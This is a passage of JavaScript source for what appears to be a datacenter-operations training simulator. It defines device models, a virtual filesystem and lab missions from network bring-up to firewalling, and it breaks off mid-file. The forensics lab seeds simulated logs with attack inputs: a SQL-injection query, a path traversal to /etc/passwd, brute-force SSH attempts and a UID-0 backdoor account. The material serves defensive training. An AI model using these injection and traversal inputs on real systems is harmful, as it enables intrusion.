/* ============================================================================
   rackroom — datacenter operations simulator
   Game engine: world state, device models, a Linux shell interpreter,
   a Cisco IOS-style interpreter (router + switch), iptables / docker models,
   the lab (mission) engine, rendering, and localStorage persistence.
   No build step, no dependencies. See README.md for the architecture tour.
============================================================================ */

"use strict";
/* ============================================================================
   rackroom — datacenter operations simulator
   Two command interpreters (Linux shell + Cisco IOS-style CLI), a virtual
   filesystem, stateful network/services/firewall, and a lab engine whose
   objectives are satisfied by typing the real-world commands.
============================================================================ */

const ATTACKER = '203.0.113.66';
const FORENSIC_IP = '198.51.100.23';
const GATEWAY  = '10.10.20.1';
const JUMPHOST = '10.10.20.5';
const LS_KEY   = 'rackroom.save.v1';

/* ----------------------------- small helpers ----------------------------- */
const $ = s => document.querySelector(s);
const el = (t,c)=>{ const e=document.createElement(t); if(c) e.className=c; return e; };
const pad = (s,n)=> String(s).padEnd(n);
const escapeHTML = s => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
const ipToInt = ip => ip.split('.').reduce((a,o)=>((a<<8)+(+o))>>>0,0)>>>0;
const maskInt = c => c===0?0:((~0)<<(32-c))>>>0;
const sameSubnet=(a,b,c)=>(ipToInt(a)&maskInt(c))===(ipToInt(b)&maskInt(c));
const intToIp = n => [24,16,8,0].map(s=>(n>>>s)&255).join('.');
const netOf=(ip,c)=>intToIp((ipToInt(ip)&maskInt(c))>>>0);
const brdOf=(ip,c)=>intToIp((ipToInt(netOf(ip,c))|(~maskInt(c)>>>0))>>>0);
const cidrToMask = c => intToIp(maskInt(c));
const isIP = s => typeof s==='string' && /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.test(s) && s.split('.').every(o=>+o<=255);
const maskToCidr = m => { if(!isIP(m)) return null; return (ipToInt(m).toString(2).match(/1/g)||[]).length; };

/* ------------------------------ device models ---------------------------- */
function freshLinux(hostname){
  return {
    kind:'linux', hostname, user:'ops', cwd:'/home/ops',
    interfaces:{ eth0:{ name:'eth0', mac:'52:54:00:9a:7c:1e', up:false, ip:null, cidr:null } },
    routes:[],
    services:{
      nginx:{ installed:false, running:false, enabled:false },
      ssh:{ installed:true, running:true, enabled:true,
            config:{ Port:'22', PermitRootLogin:'prohibit-password', PasswordAuthentication:'yes' } }
    },
    firewall:{ enabled:false, rules:[] },
    iptables:{ policy:{INPUT:'ACCEPT',FORWARD:'ACCEPT',OUTPUT:'ACCEPT'}, INPUT:[], FORWARD:[], OUTPUT:[] },
    docker:{ images:[], containers:[], pushed:[] },
    packages:['openssh-server','coreutils','iproute2','ufw','bash'],
    disk:{ size:40*1024**3, base:8.2*1024**3, held:0 }, journal:[], locked:{},
    fs: baseFS(hostname)
  };
}
function freshCisco(hostname){
  return {
    kind:'cisco', variant:'router', hostname, mode:'user', curIf:null, curVlan:null, saved:false,
    staticRoutes:[],
    interfaces:{
      'Gi0/0':{ name:'GigabitEthernet0/0', short:'Gi0/0', ip:null, mask:null, shutdown:true, desc:null },
      'Gi0/1':{ name:'GigabitEthernet0/1', short:'Gi0/1', ip:null, mask:null, shutdown:true, desc:null }
    }
  };
}
function freshCiscoSwitch(hostname){
  const sp=(a)=>({ switchport:{ mode:'dynamic auto', access:1, trunkAllowed:'all', encap:null }, shutdown:false, desc:null, access:a });
  return {
    kind:'cisco', variant:'switch', hostname, mode:'user', curIf:null, curVlan:null, saved:false,
    staticRoutes:[],
    vlans:{ 1:{id:1,name:'default'} },
    interfaces:{
      'Fa0/1':{ name:'FastEthernet0/1', short:'Fa0/1', ...sp() },
      'Fa0/2':{ name:'FastEthernet0/2', short:'Fa0/2', ...sp() },
      'Fa0/3':{ name:'FastEthernet0/3', short:'Fa0/3', ...sp() },
      'Fa0/4':{ name:'FastEthernet0/4', short:'Fa0/4', ...sp() },
      'Gi0/1':{ name:'GigabitEthernet0/1', short:'Gi0/1', ...sp() }
    }
  };
}

/* virtual filesystem as a flat path → node map */
function baseFS(host){
  const sshd =
`# /etc/ssh/sshd_config — OpenSSH daemon configuration
Port 22
#AddressFamily any
#ListenAddress 0.0.0.0

#HostKey /etc/ssh/ssh_host_ed25519_key

# Authentication:
#LoginGraceTime 2m
PermitRootLogin prohibit-password
#StrictModes yes
#MaxAuthTries 6

PasswordAuthentication yes
#PubkeyAuthentication yes

UsePAM yes
X11Forwarding no
PrintMotd no
`;
  const readme =
`Welcome to ${host}.

This is a training host in the rackroom lab environment. Everything you
type here behaves like a real Ubuntu server. Try:  ls   cat README.txt   ip a

Run  help  at any time to list available commands, or  hint  for a nudge.
`;
  const index =
`<!DOCTYPE html>
<html><head><title>Welcome to nginx!</title></head>
<body><h1>Welcome to nginx!</h1>
<p>If you see this page, the nginx web server is successfully installed
and working. Further configuration is required.</p>
</body></html>`;
  return {
    '/':{t:'d'}, '/home':{t:'d'}, '/home/ops':{t:'d'}, '/tmp':{t:'d'},
    '/home/ops/README.txt':{t:'f',c:readme},
    '/etc':{t:'d'}, '/etc/ssh':{t:'d'}, '/etc/ssh/sshd_config':{t:'f',c:sshd},
    '/etc/hostname':{t:'f',c:host+'\n'},
    '/etc/hosts':{t:'f',c:`127.0.0.1 localhost\n127.0.1.1 ${host}\n`},
    '/etc/resolv.conf':{t:'f',c:'nameserver 127.0.0.53\noptions edns0 trust-ad\nsearch rackroom.local\n'},
    '/etc/os-release':{t:'f',c:'PRETTY_NAME="Ubuntu 24.04.1 LTS"\nNAME="Ubuntu"\nVERSION_ID="24.04"\nVERSION="24.04.1 LTS (Noble Numbat)"\nVERSION_CODENAME=noble\nID=ubuntu\nID_LIKE=debian\nHOME_URL="https://www.ubuntu.com/"\n'},
    '/etc/cron.d':{t:'d'},
    '/etc/passwd':{t:'f',c:
`root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
sshd:x:104:65534::/run/sshd:/usr/sbin/nologin
ops:x:1000:1000:ops:/home/ops:/bin/bash
`},
    '/etc/group':{t:'f',c:'root:x:0:\nadm:x:4:ops\nsudo:x:27:ops\nwww-data:x:33:\nops:x:1000:\n'},
    '/etc/sudoers':{t:'f',m:'440',c:'Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n'},
    '/var':{t:'d'}, '/var/log':{t:'d'}, '/var/www':{t:'d'}, '/var/www/html':{t:'d'},
    '/var/www/html/index.html':{t:'f',c:index},
    '/var/log/syslog':{t:'f',c:
`Oct  4 02:00:14 ${host} systemd[1]: Started Daily apt download activities.
Oct  4 02:00:15 ${host} systemd[1]: Reached target Timers.
Oct  4 02:17:01 ${host} CRON[1544]: (root) CMD (cd / && run-parts /etc/cron.hourly)
`}
  };
}

/* --------------------------------- world --------------------------------- */
const world = {
  devices:{}, activeId:null,
  events:{},
  history:[], histIdx:0,
  missionDone:false,
  xp:0, completed:new Set(),
  current:0, editor:{ open:false, path:null, elevated:false },
  mission:null, mode:'lab',        // 'lab' | 'pager' | 'sandbox' | 'exam'
  exams:{}, log:{},                // persisted: exam role → {time,at}; lab id → {at,hints} of its last run
  awards:{},                       // persisted: 'lab:objective' → XP, paid once ever
  net:null,                        // cabling of labs that use the packet simulator (js/net.js)
  asUser:null, elevated:false,     // who the current command runs as
  met:new Set(), hintLvl:{}, hintsUsed:0, cmds:[], startedAt:0,
  ask:null,                        // pending interactive question { prompt, cb }
  // shell plumbing (see js/shell.js)
  capture:null, stdin:null, shown:[], reads:new Set(), status:0, hold:0, checkPending:false, hushErr:false, mergeErr:false, lastLine:''
};
const EXTRA_CMDS=Object.create(null);               // command name → handler(args, elevated, line), filled by the other scripts
const APT=Object.create(null);                      // package name → { ver, files, svc, setup(d) }, installable besides nginx
const SCRIPTS=Object.create(null);                  // absolute script path → handler, for runnable lab scripts
function D(){ return world.devices[world.activeId]; }
function M(){ return world.mission||MISSIONS[world.current]; }
/* may only root write here? */
function needsRoot(p){
  const u=world.asUser||D().user, n=fsGet(p), up=n?null:fsGet(p.replace(/\/[^/]+$/,'')||'/');
  if(p==='/dev/null') return false;
  if(n&&(n.o||n.m)) return !mayAccess(p,n,2,u);
  if(up&&(up.o||up.m)) return !mayAccess(p.replace(/\/[^/]+$/,''),up,2,u);
  return !(p.startsWith('/home/'+u)||p.startsWith('/tmp'));
}
/* file modes and owners: stored on the node only when they differ from the defaults */
const modeOf=n=>n.m||(n.t==='d'||n.x?'755':'644');
function ownerOf(p,n){ if(n.o) return n.o.split(':'); const h=/^\/home\/([^/]+)/.exec(p), u=h?h[1]:/^\/tmp\/./.test(p)?D().user:'root'; return [u,u]; }
function groupRows(){ return ((D().fs['/etc/group']||{}).c||'').split('\n').filter(Boolean).map(l=>l.split(':')); }
function groupsOf(u){
  const pw=((D().fs['/etc/passwd']||{}).c||'').split('\n').map(l=>l.split(':')).find(r=>r[0]===u), R=groupRows();
  const prim=pw?(R.find(g=>g[2]===pw[3])||[u,'x',pw[3]]):[u,'x','?'];
  return [prim,...R.filter(g=>g[0]!==prim[0]&&(g[3]||'').split(',').includes(u))];
}
function mayAccess(p,n,bit,u){
  if(u==='root') return true;
  const [o,g]=ownerOf(p,n), m=modeOf(n).slice(-3); return !!(+m[u===o?0:groupsOf(u).some(x=>x[0]===g)?1:2]&bit);
}
const canRead=(p,n)=>(world.elevated&&!world.asUser)||!n.m||mayAccess(p,n,4,world.asUser||D().user);
/* the single place file content changes, so config parsers always run */
function putFile(path,content){
  path=realPath(path);
  const n=D().fs[path];
  if(n){ n.c=content; delete n.sz; } else D().fs[path]={t:'f',c:content};
  if(path==='/etc/ssh/sshd_config') parseSshd(content);
  check();
}

/* -------------------------------- missions ------------------------------- */
function linuxOnline(){
  const d=freshLinux('web-01');
  d.interfaces.eth0.up=true; d.interfaces.eth0.ip='10.10.20.10'; d.interfaces.eth0.cidr=24;
  d.routes.push({default:true,via:GATEWAY});
  return d;
}
const MISSIONS = [
  {
    id:'orientation', role:'SysAdmin', roleCls:'role-sys', title:'First shift: orientation',
    brief:[
      "You just badged into the server room. Host <code>web-01</code> is on the console in front of you.",
      "Before touching anything in production, learn to look around. These are the same read-only commands you'd run to get your bearings on any unfamiliar box.",
      "Nothing here is destructive, so explore freely."
    ],
    setup(){ world.devices={ 'web-01':freshLinux('web-01') }; world.activeId='web-01'; },
    objectives:[
      {id:'pwd', text:'Print your current working directory', hint:'pwd', check:()=>!!world.events.pwd },
      {id:'ls', text:'List the files in your home directory', hint:'ls', check:()=>!!world.events.ls },
      {id:'whoami', text:'Check which account you are logged in as', hint:'whoami', check:()=>!!world.events.whoami },
      {id:'ipaddr', text:'Inspect the network interfaces', hint:'ip a      (or: ip addr)', check:()=>!!world.events.ipaddr },
    ]
  },
  {
    id:'netbringup', role:'SysAdmin', roleCls:'role-sys', title:'Bring the server onto the network',
    brief:[
      "<code>web-01</code> has been racked but its data interface <code>eth0</code> is down with no address. Give it a static IP and a route to the gateway.",
      "Target config: IP <code>10.10.20.10/24</code>, gateway <code>10.10.20.1</code>.",
      "Order matters, just like the real thing: an interface needs an address and a live link before a default route will take."
    ],
    setup(){ world.devices={'web-01':freshLinux('web-01')}; world.activeId='web-01'; },
    objectives:[
      {id:'ip', text:'Assign 10.10.20.10/24 to eth0', hint:'sudo ip addr add 10.10.20.10/24 dev eth0',
        check:()=>{const e=D().interfaces.eth0;return e.ip==='10.10.20.10'&&e.cidr===24;} },
      {id:'up', text:'Bring the eth0 link up', hint:'sudo ip link set eth0 up', check:()=>D().interfaces.eth0.up },
      {id:'route', text:'Add a default route via 10.10.20.1', hint:'sudo ip route add default via 10.10.20.1',
        check:()=>D().routes.some(r=>r.default&&r.via===GATEWAY) },
      {id:'ping', text:'Ping the gateway (10.10.20.1) successfully', hint:'ping 10.10.20.1', check:()=>!!world.events.ping_gw },
    ]
  },
  {
    id:'deploy', role:'DevOps', roleCls:'role-dev', title:'Deploy the web service',
    brief:[
      "Networking is sorted. Now stand up the company's web service on <code>web-01</code> using nginx.",
      "Install the package, start the service, and make sure it comes back after a reboot. Then confirm the site actually responds.",
      "The box already has outbound connectivity, so the package manager can reach its mirrors."
    ],
    setup(){ world.devices={'web-01':linuxOnline()}; world.activeId='web-01'; },
    objectives:[
      {id:'install', text:'Install nginx', hint:'sudo apt install nginx', check:()=>D().services.nginx.installed },
      {id:'start', text:'Start the nginx service', hint:'sudo systemctl start nginx', check:()=>D().services.nginx.running },
      {id:'enable', text:'Enable nginx to start on boot', hint:'sudo systemctl enable nginx', check:()=>D().services.nginx.enabled },
      {id:'verify', text:'Confirm the site responds locally', hint:'curl http://localhost', check:()=>!!world.events.curl_ok },
    ]
  },
  {
    id:'harden', role:'Security', roleCls:'role-sec', title:'Lock it down',
    brief:[
      "The service is live and exposed. Harden <code>web-01</code> before the auditors look.",
      "Put up a host firewall that only allows SSH and HTTP, then turn it on. Finally, stop anyone logging straight in as <code>root</code> over SSH.",
      "Editing the sshd config uses <code>nano</code>: a real editor opens. Save with <b>Ctrl+O</b>, exit with <b>Ctrl+X</b>."
    ],
    setup(){ const d=linuxOnline(); d.services.nginx={installed:true,running:true,enabled:true}; world.devices={'web-01':d}; world.activeId='web-01'; },
    objectives:[
      {id:'allow22', text:'Allow SSH (22/tcp) through the firewall', hint:'sudo ufw allow 22/tcp      (or: sudo ufw allow ssh)',
        check:()=>D().firewall.rules.some(r=>r.port===22&&r.action==='ALLOW') },
      {id:'allow80', text:'Allow HTTP (80/tcp) through the firewall', hint:'sudo ufw allow 80/tcp      (or: sudo ufw allow http)',
        check:()=>D().firewall.rules.some(r=>r.port===80&&r.action==='ALLOW') },
      {id:'enable', text:'Enable the firewall', hint:'sudo ufw enable', check:()=>D().firewall.enabled },
      {id:'noroot', text:'Disable root login over SSH', hint:'sudo nano /etc/ssh/sshd_config\n(change the line to  PermitRootLogin no  then Ctrl+O, Enter, Ctrl+X)',
        check:()=>D().services.ssh.config.PermitRootLogin==='no' },
      {id:'restart', text:'Restart SSH to apply the change', hint:'sudo systemctl restart ssh',
        check:()=>!!world.events.sshd_restarted && D().services.ssh.config.PermitRootLogin==='no' },
    ]
  },
  {
    id:'iptables', role:'Security', roleCls:'role-sec', title:'Firewall by hand: iptables',
    brief:[
      "Same goal as the last lab — only SSH and HTTP reachable — but <code>web-01</code> has no ufw here. You'll build the ruleset directly with <code>iptables</code>, the netfilter frontend ufw sits on top of.",
      "Build the INPUT chain in order: permit loopback, permit established/related return traffic, permit SSH and HTTP, then flip the default policy to <code>DROP</code>.",
      "Order is everything in iptables — rules match top-down. Set the policy to DROP <i>before</i> allowing SSH and you'd lock yourself out of a real box. Check your work with <code>sudo iptables -L -n</code> or <code>sudo iptables -S</code>."
    ],
    setup(){ const d=linuxOnline(); d.services.nginx={installed:true,running:true,enabled:true}; world.devices={'web-01':d}; world.activeId='web-01'; },
    objectives:[
      {id:'lo', text:'Allow all traffic on the loopback interface', hint:'sudo iptables -A INPUT -i lo -j ACCEPT',
        check:()=>D().iptables.INPUT.some(r=>r.in==='lo'&&r.target==='ACCEPT') },
      {id:'estab', text:'Allow established & related return traffic', hint:'sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT',
        check:()=>D().iptables.INPUT.some(r=>r.ctstate&&/ESTABLISHED/i.test(r.ctstate)&&r.target==='ACCEPT') },
      {id:'ssh', text:'Allow inbound SSH (tcp/22)', hint:'sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT',
        check:()=>D().iptables.INPUT.some(r=>r.proto==='tcp'&&r.dport==='22'&&r.target==='ACCEPT') },
      {id:'http', text:'Allow inbound HTTP (tcp/80)', hint:'sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT',
        check:()=>D().iptables.INPUT.some(r=>r.proto==='tcp'&&r.dport==='80'&&r.target==='ACCEPT') },
      {id:'drop', text:'Set the default INPUT policy to DROP', hint:'sudo iptables -P INPUT DROP      (do this LAST)',
        check:()=>D().iptables.policy.INPUT==='DROP' },
      {id:'verify', text:'Review the finished ruleset', hint:'sudo iptables -L -n      (or: sudo iptables -S)',
        check:()=>!!world.events.ipt_listed&&D().iptables.policy.INPUT==='DROP'&&D().iptables.INPUT.length>=4 },
    ]
  },
  {
    id:'router', role:'NetEng', roleCls:'role-net', title:'Configure the core router',
    brief:[
      "You're on the console of <code>core-rtr</code>, a Cisco-style router fresh out of the box: default hostname, every interface shut.",
      "Climb into privileged mode, name it <code>CORE</code>, and bring up <code>Gi0/0</code> as the gateway: <code>10.10.20.1 255.255.255.0</code>. Then save so it survives a power-cycle.",
      "IOS abbreviations work (<code>conf t</code>, <code>int gi0/0</code>, <code>no shut</code>). Verify with <code>show ip interface brief</code> and <code>show running-config</code>."
    ],
    setup(){ world.devices={ 'core-rtr':freshCisco('Router') }; world.activeId='core-rtr'; },
    objectives:[
      {id:'enable', text:'Enter privileged EXEC mode', hint:'enable', check:()=>!!world.events.cisco_enable },
      {id:'hostname', text:'Set the hostname to CORE', hint:'configure terminal\nhostname CORE', check:()=>D().hostname==='CORE' },
      {id:'ipif', text:'Give Gi0/0 the address 10.10.20.1 255.255.255.0', hint:'interface gig0/0\nip address 10.10.20.1 255.255.255.0',
        check:()=>{const i=D().interfaces['Gi0/0'];return i.ip===GATEWAY&&i.mask==='255.255.255.0';} },
      {id:'noshut', text:'Bring up Gi0/0 (no shutdown)', hint:'no shutdown      (while in interface gig0/0)',
        check:()=>!!D().interfaces['Gi0/0'].ip && D().interfaces['Gi0/0'].shutdown===false },
      {id:'save', text:'Save the running config to startup', hint:'end\nwrite memory      (or: copy run start)', check:()=>D().saved },
    ]
  },
  {
    id:'staticroute', role:'NetEng', roleCls:'role-net', title:'Static routes between two sites',
    brief:[
      "Two routers connect two offices over a point-to-point link. The interfaces are already up; neither router knows how to reach the <i>other</i> side's LAN yet.",
      "Topology:  <code>R1</code> LAN <code>192.168.1.0/24</code> — R1 <code>10.0.12.1</code> ⇄ <code>10.0.12.2</code> R2 — <code>R2</code> LAN <code>192.168.2.0/24</code>.",
      "Add a static route on each router for the far LAN, then prove it works. Switch consoles with <code>connect R2</code> / <code>connect R1</code> (or click a device in the rack).",
    ],
    setup(){
      const r1=freshCisco('R1'), r2=freshCisco('R2');
      r1.mode='priv'; r2.mode='priv';
      Object.assign(r1.interfaces['Gi0/0'],{ip:'10.0.12.1',mask:'255.255.255.252',shutdown:false,desc:'LINK-TO-R2'});
      Object.assign(r1.interfaces['Gi0/1'],{ip:'192.168.1.1',mask:'255.255.255.0',shutdown:false,desc:'LAN-A'});
      Object.assign(r2.interfaces['Gi0/0'],{ip:'10.0.12.2',mask:'255.255.255.252',shutdown:false,desc:'LINK-TO-R1'});
      Object.assign(r2.interfaces['Gi0/1'],{ip:'192.168.2.1',mask:'255.255.255.0',shutdown:false,desc:'LAN-B'});
      world.devices={ 'r1':r1, 'r2':r2 }; world.activeId='r1';
    },
    objectives:[
      {id:'r1route', text:'On R1, add a static route to 192.168.2.0/24 via 10.0.12.2', hint:'(on R1)\nconfigure terminal\nip route 192.168.2.0 255.255.255.0 10.0.12.2\nend',
        check:()=>world.devices.r1.staticRoutes.some(r=>r.net==='192.168.2.0'&&r.mask==='255.255.255.0'&&r.via==='10.0.12.2') },
      {id:'r1ping', text:'From R1, ping 192.168.2.1 successfully', hint:'(on R1)\nping 192.168.2.1', check:()=>!!world.events.ping_r1 },
      {id:'r2route', text:'On R2, add a static route to 192.168.1.0/24 via 10.0.12.1', hint:'connect R2\nconfigure terminal\nip route 192.168.1.0 255.255.255.0 10.0.12.1\nend',
        check:()=>world.devices.r2.staticRoutes.some(r=>r.net==='192.168.1.0'&&r.mask==='255.255.255.0'&&r.via==='10.0.12.1') },
      {id:'r2ping', text:'From R2, ping 192.168.1.1 successfully', hint:'(on R2)\nping 192.168.1.1', check:()=>!!world.events.ping_r2 },
      {id:'save', text:'Save the config on both routers', hint:'write memory\nconnect R1\nwrite memory',
        check:()=>world.devices.r1.saved&&world.devices.r2.saved },
    ]
  },
  {
    id:'vlans', role:'NetEng', roleCls:'role-net', title:'VLANs & trunking on a switch',
    brief:[
      "Access-layer switch <code>SW1</code> needs to separate two departments and hand both to the router upstream.",
      "Create <code>VLAN 10 (SALES)</code> and <code>VLAN 20 (ENG)</code>. Put <code>Fa0/1</code> in SALES and <code>Fa0/2</code> in ENG as access ports. Make the uplink <code>Gi0/1</code> an 802.1Q trunk so both VLANs reach the router.",
      "Verify with <code>show vlan brief</code> and <code>show interfaces trunk</code>. IOS abbreviations work (<code>int fa0/1</code>, <code>sw mo acc</code>, <code>sw acc vl 10</code>)."
    ],
    setup(){ const sw=freshCiscoSwitch('SW1'); sw.mode='priv'; world.devices={ 'sw1':sw }; world.activeId='sw1'; },
    objectives:[
      {id:'mkvlan', text:'Create VLAN 10 (SALES) and VLAN 20 (ENG)', hint:'configure terminal\nvlan 10\n name SALES\nvlan 20\n name ENG',
        check:()=>{const v=D().vlans;return v[10]&&v[20]&&/sales/i.test(v[10].name)&&/eng/i.test(v[20].name);} },
      {id:'acc1', text:'Make Fa0/1 an access port in VLAN 10', hint:'interface fa0/1\n switchport mode access\n switchport access vlan 10',
        check:()=>{const i=D().interfaces['Fa0/1'].switchport;return i.mode==='access'&&i.access===10;} },
      {id:'acc2', text:'Make Fa0/2 an access port in VLAN 20', hint:'interface fa0/2\n switchport mode access\n switchport access vlan 20',
        check:()=>{const i=D().interfaces['Fa0/2'].switchport;return i.mode==='access'&&i.access===20;} },
      {id:'trunk', text:'Configure the uplink Gi0/1 as an 802.1Q trunk', hint:'interface gi0/1\n switchport trunk encapsulation dot1q\n switchport mode trunk',
        check:()=>D().interfaces['Gi0/1'].switchport.mode==='trunk' },
      {id:'save', text:'Save the running config', hint:'end\nwrite memory', check:()=>D().saved },
    ]
  },
  {
    id:'docker', role:'DevOps', roleCls:'role-dev', title:'Containerize & ship with CI',
    brief:[
      "The app has a <code>Dockerfile</code> in <code>~/app</code>. Take it from source to a running, published container — a shrunk-down CI/CD pipeline.",
      "Run the test suite first (shift-left), build the image, run it mapping host <code>8080</code> → container <code>80</code>, confirm it serves, then push the release to the registry.",
      "Start with <code>cd app</code> and <code>cat Dockerfile</code>. Explore with <code>docker ps</code>, <code>docker images</code>, <code>docker logs</code>."
    ],
    setup(){
      const d=linuxOnline();
      d.fs['/home/ops/app']={t:'d'};
      d.fs['/home/ops/app/Dockerfile']={t:'f',c:
`FROM python:3.12-slim
WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY . .
EXPOSE 80
CMD ["gunicorn","-b","0.0.0.0:80","app:app"]`};
      d.fs['/home/ops/app/requirements.txt']={t:'f',c:"flask==3.0.3\ngunicorn==22.0.0\n"};
      d.fs['/home/ops/app/app.py']={t:'f',c:
`from flask import Flask, jsonify
app = Flask(__name__)

@app.get("/")
def health():
    return jsonify(status="ok", service="company-web", version="1.0")
`};
      d.fs['/home/ops/app/run-ci.sh']={t:'f',c:
`#!/usr/bin/env bash
set -euo pipefail
echo "running test suite..."
pytest -q
`, x:true};
      d.fs['/home/ops/app/test_app.py']={t:'f',c:
`def test_health(client):
    assert client.get("/").json["status"] == "ok"
`};
      world.devices={'web-01':d}; world.activeId='web-01';
    },
    objectives:[
      {id:'ci', text:'Run the test suite before building', hint:'cd app\n./run-ci.sh      (or: make test)', check:()=>!!world.events.ci_passed },
      {id:'build', text:'Build the image company-web:1.0', hint:'docker build -t company-web:1.0 .      (from inside ~/app)',
        check:()=>D().docker.images.some(i=>i.repo==='company-web'&&i.tag==='1.0') },
      {id:'run', text:'Run it detached, publishing 8080→80, named web', hint:'docker run -d -p 8080:80 --name web company-web:1.0',
        check:()=>D().docker.containers.some(c=>c.running&&/8080->80/.test(c.ports)) },
      {id:'curl', text:'Confirm the containerized app responds on :8080', hint:'curl http://localhost:8080', check:()=>!!world.events.docker_curl_ok },
      {id:'push', text:'Tag and push the release to registry.local', hint:'docker tag company-web:1.0 registry.local/company-web:1.0\ndocker push registry.local/company-web:1.0',
        check:()=>D().docker.pushed.includes('registry.local/company-web:1.0') },
    ]
  },
  {
    id:'incident', threat:ATTACKER, role:'Security', roleCls:'role-sec', title:'Incident: SSH brute force',
    brief:[
      "<span class='alert-word'>Alert.</span> Monitoring flagged a flood of failed SSH logins against <code>web-01</code>. Investigate, identify the source, and shut it out.",
      "Read the auth log to confirm what's happening and find the attacker's IP, then block it at the firewall and verify the block landed.",
      "<code>grep Failed /var/log/auth.log</code> narrows it down fast. <code>ss -tn</code> shows live connections."
    ],
    setup(){
      const d=linuxOnline();
      d.services.nginx={installed:true,running:true,enabled:true};
      d.firewall={enabled:true, rules:[
        {to:'22/tcp',action:'ALLOW',from:'Anywhere',port:22,proto:'tcp'},
        {to:'80/tcp',action:'ALLOW',from:'Anywhere',port:80,proto:'tcp'}
      ]};
      const lines=[
        `Oct  4 03:02:11 web-01 sshd[1803]: Accepted publickey for ops from ${JUMPHOST} port 51822 ssh2`,
        `Oct  4 03:02:11 web-01 sshd[1803]: pam_unix(sshd:session): session opened for user ops`,
      ];
      const users=['admin','root','test','oracle','postgres','ubuntu','user','git','jenkins','deploy'];
      let p=40100;
      for(let i=0;i<22;i++){
        const u=users[i%users.length];
        const mm=String(21+Math.floor(i/3)).padStart(2,'0'), ss=String((i*7)%60).padStart(2,'0');
        lines.push(`Oct  4 03:${mm}:${ss} web-01 sshd[${2100+i}]: Failed password for ${i%4===0?'':'invalid user '}${u} from ${ATTACKER} port ${p++} ssh2`);
      }
      lines.push(`Oct  4 03:29:40 web-01 sshd[2140]: message repeated 5 times: [ Failed password for root from ${ATTACKER} port ${p++} ssh2]`);
      d.fs['/var/log/auth.log']={t:'f',c:lines.join('\n')+'\n'};
      world.devices={'web-01':d}; world.activeId='web-01';
    },
    objectives:[
      {id:'log', text:'Review the auth log for failed logins', hint:'grep Failed /var/log/auth.log      (or: cat /var/log/auth.log)', check:()=>!!world.events.viewed_authlog },
      {id:'block', text:'Block the attacking IP (203.0.113.66)', hint:`sudo ufw deny from ${ATTACKER}      (or: sudo iptables -A INPUT -s ${ATTACKER} -j DROP)`,
        check:()=>attackerBlocked(ATTACKER) },
      {id:'verify', text:'Verify the block is in place', hint:'sudo ufw status      (or: sudo iptables -L -n)',
        check:()=>(!!world.events.verified_block||(!!world.events.ipt_listed&&D().iptables.INPUT.some(r=>r.src===ATTACKER))) && attackerBlocked(ATTACKER) },
    ]
  },
  {
    id:'forensics', threat:FORENSIC_IP, role:'Security', roleCls:'role-sec', title:'Breach forensics',
    brief:[
      "<span class='alert-word'>Post-incident.</span> <code>web-01</code> was compromised overnight. Reconstruct the attack from the logs, find how the attacker persisted, and contain the account they're abusing.",
      "The evidence is spread across several files: <code>/var/log/auth.log</code>, <code>/var/log/nginx/access.log</code>, <code>/etc/cron.d/</code>, and <code>/etc/passwd</code>. Each objective completes when you surface its piece of evidence.",
      "Hunt with <code>grep</code>: e.g. <code>grep Accepted /var/log/auth.log</code>, <code>grep -i sqlmap /var/log/nginx/access.log</code>. <code>cat</code> works too."
    ],
    setup(){
      const d=linuxOnline();
      d.services.nginx={installed:true,running:true,enabled:true};
      d.firewall={enabled:true, rules:[
        {to:'22/tcp',action:'ALLOW',from:'Anywhere',port:22,proto:'tcp'},
        {to:'80/tcp',action:'ALLOW',from:'Anywhere',port:80,proto:'tcp'}
      ]};
      const auth=[];
      let p=51000;
      for(let i=0;i<9;i++) auth.push(`Oct  3 23:${String(41+Math.floor(i/3)).padStart(2,'0')}:${String((i*11)%60).padStart(2,'0')} web-01 sshd[${3100+i}]: Failed password for ${i%3===0?'':'invalid user '}webadmin from ${FORENSIC_IP} port ${p++} ssh2`);
      auth.push(`Oct  3 23:47:52 web-01 sshd[3140]: Accepted password for webadmin from ${FORENSIC_IP} port ${p++} ssh2`);
      auth.push(`Oct  3 23:47:52 web-01 sshd[3140]: pam_unix(sshd:session): session opened for user webadmin(uid=1001)`);
      auth.push(`Oct  3 23:49:03 web-01 sudo:  webadmin : TTY=pts/1 ; PWD=/home/webadmin ; USER=root ; COMMAND=/bin/bash`);
      auth.push(`Oct  3 23:49:03 web-01 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by webadmin(uid=1001)`);
      auth.push(`Oct  3 23:51:18 web-01 useradd[3201]: new user: name=support, UID=0, GID=0, home=/home/support, shell=/bin/bash`);
      d.fs['/var/log/auth.log']={t:'f',c:auth.join('\n')+'\n'};
      d.fs['/var/log/nginx']={t:'d'};
      const acc=[
`${FORENSIC_IP} - - [03/Oct/2026:23:30:11 +0000] "GET / HTTP/1.1" 200 612 "-" "Mozilla/5.0 (Nikto/2.5.0)"`,
`${FORENSIC_IP} - - [03/Oct/2026:23:30:14 +0000] "GET /admin HTTP/1.1" 404 153 "-" "sqlmap/1.8"`,
`${FORENSIC_IP} - - [03/Oct/2026:23:30:16 +0000] "GET /products?id=1%27%20OR%20%271%27=%271 HTTP/1.1" 500 455 "-" "sqlmap/1.8"`,
`${FORENSIC_IP} - - [03/Oct/2026:23:30:22 +0000] "GET /../../../../etc/passwd HTTP/1.1" 400 182 "-" "sqlmap/1.8"`,
`${FORENSIC_IP} - - [03/Oct/2026:23:31:05 +0000] "POST /upload.php HTTP/1.1" 200 34 "-" "curl/8.5.0"`,
`10.10.20.5 - - [04/Oct/2026:06:02:40 +0000] "GET / HTTP/1.1" 200 612 "-" "curl/8.5.0"`
      ];
      d.fs['/var/log/nginx/access.log']={t:'f',c:acc.join('\n')+'\n'};
      d.fs['/etc/cron.d/apache-backup']={t:'f',c:
